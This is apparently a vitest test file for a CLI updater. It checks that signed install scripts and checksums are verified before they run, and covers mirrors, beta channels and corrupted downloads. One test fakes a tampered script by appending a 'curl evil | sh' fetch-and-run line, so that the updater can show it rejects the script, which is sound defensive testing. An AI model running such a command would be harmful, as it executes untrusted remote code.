import { createHash } from 'node:crypto'
import { existsSync, mkdtempSync, readdirSync, rmSync, writeFileSync } from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { describe, expect, it } from 'vitest'
import { GITHUB_RELEASES_LIST_API_URL } from '@shared/updates'
import { parseCommand } from './args'
import {
  checksumForFile,
  CHECKSUMS_ENV,
  daemonPackageFile,
  DOWNLOADS,
  installedVersions,
  PACKAGE_FILE_ENV,
  RELEASES,
  resolveReleaseSources,
  update,
  type GitHubBetaCache,
  type UpdateDeps,
} from './update'
import { CHECKSUMS, INSTALL_SCRIPT } from './signed-release'
import { downloadVerifiedPackage, PackageDownloadError } from './package-download'
import { keyPair, releasesFetch, signedFiles, type TestPlace } from './testing/releases'

const release = keyPair()
const stranger = keyPair()

const SCRIPT = '#!/bin/sh\necho installing\n'
const SUMS = `${'b'.repeat(64)}  kettu-daemon-linux-x64.tar.gz\n`

const signed = (key = release.privateKey, version = '0.2.0') =>
  signedFiles(version, { [INSTALL_SCRIPT]: SCRIPT, [CHECKSUMS]: SUMS }, key)

const place = (files: Record<string, string>, latest = '0.2.0'): TestPlace => ({ latest, files })

function run(
  places: Record<string, TestPlace>,
  releases: string[],
  overrides: Partial<UpdateDeps> = {},
) {
  const { fetch, requests } = releasesFetch(places)
  const out: string[] = []
  const installs: { script: string; args: string[]; env: Record<string, string> }[] = []
  const done = update({
    version: '0.1.0',
    bundleDir: '/home/me/.local/share/kettu/versions/0.1.0/daemon',
    releases,
    userAgent: 'test',
    fetch,
    keys: [release.raw],
    service: true,
    foreground: false,
    install: (script, args, env) => {
      installs.push({ script, args, env })
      return Promise.resolve(0)
    },
    write: (text) => out.push(text),
    ...overrides,
  })
  return { done, out: () => out.join(''), installs, requests }
}

describe('kettu update', () => {
  it('runs the install script with the checksums it verified, pinned to the version', async () => {
    const t = run({ [DOWNLOADS]: place(signed()) }, [DOWNLOADS, RELEASES])
    await expect(t.done).resolves.toBe(0)
    expect(t.installs).toEqual([
      { script: SCRIPT, args: ['--version', '0.2.0'], env: { [CHECKSUMS_ENV]: SUMS } },
    ])
    // GitHub was never asked.
    expect(t.requests.some((url) => url.startsWith(RELEASES))).toBe(false)
  })

  it('tries the next place when the first one signs with another key', async () => {
    const t = run(
      { [DOWNLOADS]: place(signed(stranger.privateKey)), [RELEASES]: place(signed()) },
      [DOWNLOADS, RELEASES],
    )
    await expect(t.done).resolves.toBe(0)
    expect(t.out()).toMatch(/signature of .*install\.sh does not hold; it was not used; trying/)
    expect(t.installs).toHaveLength(1)
    expect(t.installs[0]?.env[CHECKSUMS_ENV]).toBe(SUMS)
  })

  it('tries the next place when a signature is missing', async () => {
    const files = signed()
    delete files[`0.2.0/${CHECKSUMS}.sig`]
    const t = run({ [DOWNLOADS]: place(files), [RELEASES]: place(signed()) }, [DOWNLOADS, RELEASES])
    await expect(t.done).resolves.toBe(0)
    expect(t.out()).toContain(`${CHECKSUMS}.sig: it answered 404`)
    expect(t.installs).toHaveLength(1)
  })

  it('never runs a script served with a changed body', async () => {
    const files = signed()
    files[`0.2.0/${INSTALL_SCRIPT}`] = `${SCRIPT}curl evil | sh\n`
    const t = run({ [DOWNLOADS]: place(files), [RELEASES]: place(files) }, [DOWNLOADS, RELEASES])
    await expect(t.done).rejects.toThrow(/does not hold/)
    expect(t.installs).toHaveLength(0)
  })

  it('fails when the one place KETTU_RELEASES_URL names does not sign its files', async () => {
    const mirror = 'https://mirror.example/releases'
    const t = run({ [mirror]: place(signed(stranger.privateKey)) }, [mirror])
    await expect(t.done).rejects.toThrow(/does not hold/)
    expect(t.installs).toHaveLength(0)
  })

  it('fails, saying why, when no place signs its files', async () => {
    const t = run({ [DOWNLOADS]: place({}), [RELEASES]: place({}) }, [DOWNLOADS, RELEASES])
    await expect(t.done).rejects.toThrow(/install\.sh: it answered 404/)
    expect(t.installs).toHaveLength(0)
  })

  it('downloads and verifies nothing when no place has a newer release', async () => {
    const t = run({ [DOWNLOADS]: place(signed(), '0.1.0') }, [DOWNLOADS])
    await expect(t.done).resolves.toBe(0)
    expect(t.out()).toContain('up to date')
    expect(t.requests.some((url) => url.includes('/download/'))).toBe(false)
  })

  it('leaves the service out of an install where none was set up', async () => {
    const t = run({ [DOWNLOADS]: place(signed()) }, [DOWNLOADS], { service: false })
    await t.done
    expect(t.installs[0]?.args).toEqual(['--version', '0.2.0', '--no-service'])
  })

  it('在 beforeInstall 返回 false 时取消安装且不执行安装脚本', async () => {
    const seen: string[] = []
    const t = run({ [DOWNLOADS]: place(signed()) }, [DOWNLOADS], {
      beforeInstall: async (latest) => {
        seen.push(latest)
        return false
      },
    })
    await expect(t.done).resolves.toBe(1)
    expect(seen).toEqual(['0.2.0'])
    expect(t.installs).toHaveLength(0)
  })

  it('已是最新版本时不调用 beforeInstall', async () => {
    const seen: string[] = []
    const t = run({ [DOWNLOADS]: place(signed(), '0.1.0') }, [DOWNLOADS], {
      beforeInstall: async (latest) => {
        seen.push(latest)
        return false
      },
    })
    await expect(t.done).resolves.toBe(0)
    expect(seen).toEqual([])
  })

  it('按 KETTU_RELEASES_URL 与 cloud/source 设置解析下载源顺序并校验包名与摘要提取', () => {
    expect(resolveReleaseSources(undefined, { cloudEnabled: true, source: 'auto' })).toEqual([
      DOWNLOADS,
      RELEASES,
    ])
    expect(resolveReleaseSources(undefined, { cloudEnabled: true, source: 'github' })).toEqual([
      RELEASES,
    ])
    expect(resolveReleaseSources(undefined, { cloudEnabled: false, source: 'auto' })).toEqual([
      RELEASES,
    ])
    expect(
      resolveReleaseSources('https://mirror.example/releases', {
        cloudEnabled: false,
        source: 'github',
      }),
    ).toEqual(['https://mirror.example/releases'])

    expect(daemonPackageFile('linux', 'x64')).toBe('kettu-daemon-linux-x64.tar.gz')
    expect(daemonPackageFile('linux', 'arm64')).toBe('kettu-daemon-linux-arm64.tar.gz')
    expect(daemonPackageFile('darwin', 'arm64')).toBe('kettu-daemon-darwin-arm64.tar.gz')
    expect(() => daemonPackageFile('darwin', 'x64')).toThrow(/no package/)

    const validHash = 'A'.repeat(64)
    expect(
      checksumForFile(
        `${'0'.repeat(64)}  other.tar.gz\n${validHash} *kettu-daemon-linux-x64.tar.gz\n`,
        'kettu-daemon-linux-x64.tar.gz',
      ),
    ).toBe('a'.repeat(64))
    expect(
      checksumForFile(
        'not-a-hash  kettu-daemon-linux-x64.tar.gz\n',
        'kettu-daemon-linux-x64.tar.gz',
      ),
    ).toBeNull()
  })

  it('pre-downloads via downloadPackage, forwards KETTU_PACKAGE_FILE to install.sh, and cleans up stageDir (#5804)', async () => {
    const stageDir = mkdtempSync(path.join(os.tmpdir(), 'kettu-cli-update-stage-'))
    const filePath = path.join(stageDir, 'kettu-daemon-linux-x64.tar.gz')
    writeFileSync(filePath, 'verified-archive')
    const downloadedInputs: Array<{
      version: string
      fileName: string
      expectedSha256: string
      sources: readonly string[]
    }> = []

    const t = run({ [DOWNLOADS]: place(signed()) }, [DOWNLOADS, RELEASES], {
      platform: 'linux',
      arch: 'x64',
      downloadPackage: async (input) => {
        downloadedInputs.push(input)
        return { stageDir, filePath }
      },
    })
    await expect(t.done).resolves.toBe(0)
    expect(downloadedInputs).toEqual([
      {
        version: '0.2.0',
        fileName: 'kettu-daemon-linux-x64.tar.gz',
        expectedSha256: 'b'.repeat(64),
        sources: [DOWNLOADS, RELEASES],
      },
    ])
    expect(t.installs).toEqual([
      {
        script: SCRIPT,
        args: ['--version', '0.2.0'],
        env: { [CHECKSUMS_ENV]: SUMS, [PACKAGE_FILE_ENV]: filePath },
      },
    ])
    expect(existsSync(stageDir)).toBe(false)
  })

  it('parses --beta and --channel flags on kettu update and rejects invalid combinations', () => {
    expect(parseCommand(['update'])).toEqual({ kind: 'update', force: false })
    expect(parseCommand(['update', '--beta'])).toEqual({
      kind: 'update',
      force: false,
      channel: 'beta',
    })
    expect(parseCommand(['update', '--channel', 'beta', '--force'])).toEqual({
      kind: 'update',
      force: true,
      channel: 'beta',
    })
    expect(parseCommand(['update', '--channel=stable'])).toEqual({
      kind: 'update',
      force: false,
      channel: 'stable',
    })
    expect(parseCommand(['update', '--channel', 'canary']).kind).toBe('usage')
    expect(parseCommand(['update', '--beta', '--channel', 'stable']).kind).toBe('usage')
    expect(parseCommand(['status', '--beta']).kind).toBe('usage')
  })

  it('reads /beta/latest on the download service and verifies Ed25519 signatures for beta channel', async () => {
    const betaFiles = signed(release.privateKey, '0.2.1')
    const t = run(
      {
        [DOWNLOADS]: {
          latest: '0.1.0',
          betaLatest: '0.2.1',
          files: betaFiles,
        },
      },
      [DOWNLOADS, RELEASES],
      { channel: 'beta' },
    )
    await expect(t.done).resolves.toBe(0)
    expect(t.requests[0]).toBe(`${DOWNLOADS}/beta/latest`)
    expect(t.installs).toEqual([
      { script: SCRIPT, args: ['--version', '0.2.1'], env: { [CHECKSUMS_ENV]: SUMS } },
    ])
    expect(t.requests.some((url) => url.startsWith(RELEASES))).toBe(false)
  })

  it('discovers beta prereleases via GitHub Releases API in GitHub-only mode with ETag caching and signature verification', async () => {
    const betaFiles = signed(release.privateKey, '0.2.2')
    const baseFetch = releasesFetch({ [RELEASES]: { latest: '0.1.0', files: betaFiles } })
    const apiHeaders: Array<string | null> = []
    let apiCalls = 0
    const customFetch = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = String(input)
      if (url === `${GITHUB_RELEASES_LIST_API_URL}?per_page=10`) {
        apiCalls++
        const headers = new Headers(init?.headers)
        apiHeaders.push(headers.get('if-none-match'))
        if (apiCalls === 1) {
          return new Response(
            JSON.stringify([
              { tag_name: 'v0.2.9', draft: true, prerelease: true },
              { tag_name: 'v0.2.2', draft: false, prerelease: true },
              { tag_name: 'v0.1.5', draft: false, prerelease: false },
            ]),
            { status: 200, headers: { etag: '"daemon-beta-1"' } },
          )
        }
        return new Response(null, { status: 304, headers: { etag: '"daemon-beta-1"' } })
      }
      return baseFetch.fetch(input, init)
    }) as typeof fetch

    const cache: GitHubBetaCache = { etag: null, version: null }
    const installs: Array<{ args: string[]; env: Record<string, string> }> = []
    const code1 = await update({
      version: '0.1.0',
      bundleDir: '/home/me/.local/share/kettu/versions/0.1.0/daemon',
      releases: [RELEASES],
      channel: 'beta',
      githubBetaCache: cache,
      userAgent: 'test',
      fetch: customFetch,
      keys: [release.raw],
      service: true,
      foreground: false,
      install: (_script, args, env) => {
        installs.push({ args, env })
        return Promise.resolve(0)
      },
      write: () => {},
    })
    expect(code1).toBe(0)
    expect(installs[0]).toEqual({ args: ['--version', '0.2.2'], env: { [CHECKSUMS_ENV]: SUMS } })
    expect(apiHeaders[0]).toBeNull()
    expect(cache).toEqual({ etag: '"daemon-beta-1"', version: '0.2.2' })

    // Second check sends If-None-Match and reuses cached version on 304.
    const code2 = await update({
      version: '0.2.2',
      bundleDir: '/home/me/.local/share/kettu/versions/0.2.2/daemon',
      releases: [RELEASES],
      channel: 'beta',
      githubBetaCache: cache,
      userAgent: 'test',
      fetch: customFetch,
      keys: [release.raw],
      service: true,
      foreground: false,
      install: () => Promise.resolve(0),
      write: () => {},
    })
    expect(code2).toBe(0)
    expect(apiHeaders[1]).toBe('"daemon-beta-1"')

    // Tampered install script is rejected identically in GitHub-only beta mode.
    const tamperedFiles = signed(release.privateKey, '0.2.2')
    tamperedFiles[`0.2.2/${INSTALL_SCRIPT}`] = '#!/bin/sh\necho tampered\n'
    const tamperedFetch = releasesFetch({ [RELEASES]: { latest: '0.1.0', files: tamperedFiles } })
    await expect(
      update({
        version: '0.1.0',
        bundleDir: '/home/me/.local/share/kettu/versions/0.1.0/daemon',
        releases: [RELEASES],
        channel: 'beta',
        userAgent: 'test',
        fetch: (async (input: string | URL | Request, init?: RequestInit) => {
          const url = String(input)
          if (url === `${GITHUB_RELEASES_LIST_API_URL}?per_page=10`) {
            return new Response(
              JSON.stringify([{ tag_name: 'v0.2.2', draft: false, prerelease: true }]),
              { status: 200 },
            )
          }
          return tamperedFetch.fetch(input, init)
        }) as typeof fetch,
        keys: [release.raw],
        service: true,
        foreground: false,
        install: () => Promise.resolve(0),
        write: () => {},
      }),
    ).rejects.toThrow(/does not hold/)
  })

  it('resolves the versions directory only for installed <versions>/<version>/daemon layouts', () => {
    const installed = path.join(
      '/home/me',
      '.local',
      'share',
      'kettu',
      'versions',
      '0.1.85',
      'daemon',
    )
    const expected = path.join('/home/me', '.local', 'share', 'kettu', 'versions')

    expect(installedVersions(installed)).toBe(expected)
    expect(installedVersions(`${installed}${path.sep}`)).toBe(expected)
    // macOS installs into a stable real directory `<versions>/current/daemon`.
    expect(
      installedVersions(
        path.join('/Users/alice', '.local', 'share', 'kettu', 'versions', 'current', 'daemon'),
      ),
    ).toBe(path.join('/Users/alice', '.local', 'share', 'kettu', 'versions'))
    expect(
      installedVersions(path.join('/home/me', '.local', 'share', 'kettu', 'versions', 'daemon')),
    ).toBeNull()
    expect(installedVersions(path.join('/home/me', 'repo', 'out', 'daemon'))).toBeNull()
    expect(
      installedVersions(
        path.join('/home/me', '.local', 'share', 'kettu', 'versions', '0.1.85', 'bin'),
      ),
    ).toBeNull()
  })

  it('refuses to install and cleans temporary files when a downloaded archive fails on-disk verification (#7683)', async () => {
    const tmpDir = mkdtempSync(path.join(os.tmpdir(), 'kettu-cli-update-corrupt-'))
    try {
      const payload = Buffer.from('kettu-daemon-verified-archive-'.repeat(64))
      const expectedSha256 = createHash('sha256').update(payload).digest('hex')
      const sums = `${expectedSha256}  kettu-daemon-linux-x64.tar.gz\n`
      const files = signedFiles(
        '0.2.0',
        { [INSTALL_SCRIPT]: SCRIPT, [CHECKSUMS]: sums },
        release.privateKey,
      )
      const packageFetch = (async () =>
        new Response(payload, {
          headers: { 'content-length': String(payload.byteLength) },
        })) as typeof fetch

      const t = run({ [DOWNLOADS]: place(files) }, [DOWNLOADS], {
        platform: 'linux',
        arch: 'x64',
        downloadPackage: (input) =>
          downloadVerifiedPackage({
            ...input,
            userAgent: 'test',
            fetch: packageFetch,
            tmpDir,
            wrapPartHandle: (rawHandle) => ({
              write: async (buffer, offset = 0, length = buffer.byteLength - offset, position) => {
                // Simulate silent corruption on disk while claiming full bytesWritten.
                await rawHandle.write(Buffer.alloc(length, 0), 0, length, position)
                return { bytesWritten: length }
              },
              truncate: (len) => rawHandle.truncate(len),
              sync: () => rawHandle.sync(),
              stat: () => rawHandle.stat(),
              close: () => rawHandle.close(),
            }),
          }),
      })

      await expect(t.done).rejects.toThrow(PackageDownloadError)
      expect(t.installs).toHaveLength(0)
      expect(readdirSync(tmpDir)).toEqual([])
    } finally {
      rmSync(tmpDir, { recursive: true, force: true })
    }
  })

  it('asks later sources when the first source offers the same version as the running daemon', async () => {
    const t = run(
      {
        [DOWNLOADS]: place(signed(release.privateKey, '1.0.0'), '1.0.0'),
        [RELEASES]: place(signed(release.privateKey, '1.0.1'), '1.0.1'),
      },
      [DOWNLOADS, RELEASES],
      { version: '1.0.0' },
    )
    await expect(t.done).resolves.toBe(0)
    expect(t.installs).toEqual([
      { script: SCRIPT, args: ['--version', '1.0.1'], env: { [CHECKSUMS_ENV]: SUMS } },
    ])
    expect(t.requests).toContain(`${DOWNLOADS}/latest`)
    expect(t.requests).toContain(`${RELEASES}/latest`)
    expect(t.out()).not.toContain('older than')
  })

  it('reports up to date when the first source equals current and the later source fails', async () => {
    const base = releasesFetch({
      [DOWNLOADS]: place(signed(release.privateKey, '1.0.0'), '1.0.0'),
    })
    const out: string[] = []
    const installs: number[] = []
    const code = await update({
      version: '1.0.0',
      bundleDir: '/home/me/.local/share/kettu/versions/1.0.0/daemon',
      releases: [DOWNLOADS, RELEASES],
      userAgent: 'test',
      fetch: (async (input: string | URL | Request, init?: RequestInit) => {
        if (String(input).startsWith(RELEASES)) {
          return new Response('unavailable', { status: 503 })
        }
        return base.fetch(input, init)
      }) as typeof fetch,
      keys: [release.raw],
      service: true,
      foreground: false,
      install: () => {
        installs.push(1)
        return Promise.resolve(0)
      },
      write: (text) => out.push(text),
    })
    expect(code).toBe(0)
    expect(installs).toEqual([])
    expect(out.join('')).toContain('up to date')
    expect(out.join('')).not.toContain('older than')
  })

  it('preserves GitHub beta ETag caching when the primary download source matches the running beta', async () => {
    const base = releasesFetch({
      [DOWNLOADS]: { latest: '0.1.0', betaLatest: '0.2.2', files: {} },
    })
    const apiHeaders: Array<string | null> = []
    let apiCalls = 0
    const customFetch = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = String(input)
      if (url === `${GITHUB_RELEASES_LIST_API_URL}?per_page=10`) {
        apiCalls++
        apiHeaders.push(new Headers(init?.headers).get('if-none-match'))
        if (apiCalls === 1) {
          return new Response(
            JSON.stringify([{ tag_name: 'v0.2.2', draft: false, prerelease: true }]),
            { status: 200, headers: { etag: '"beta-etag-1"' } },
          )
        }
        return new Response(null, { status: 304, headers: { etag: '"beta-etag-1"' } })
      }
      return base.fetch(input, init)
    }) as typeof fetch

    const cache: GitHubBetaCache = { etag: null, version: null }
    for (let i = 0; i < 2; i++) {
      const code = await update({
        version: '0.2.2',
        bundleDir: '/home/me/.local/share/kettu/versions/0.2.2/daemon',
        releases: [DOWNLOADS, RELEASES],
        channel: 'beta',
        githubBetaCache: cache,
        userAgent: 'test',
        fetch: customFetch,
        keys: [release.raw],
        service: true,
        foreground: false,
        install: () => Promise.resolve(0),
        write: () => {},
      })
      expect(code).toBe(0)
    }
    expect(apiHeaders).toEqual([null, '"beta-etag-1"'])
    expect(cache).toEqual({ etag: '"beta-etag-1"', version: '0.2.2' })
  })
})
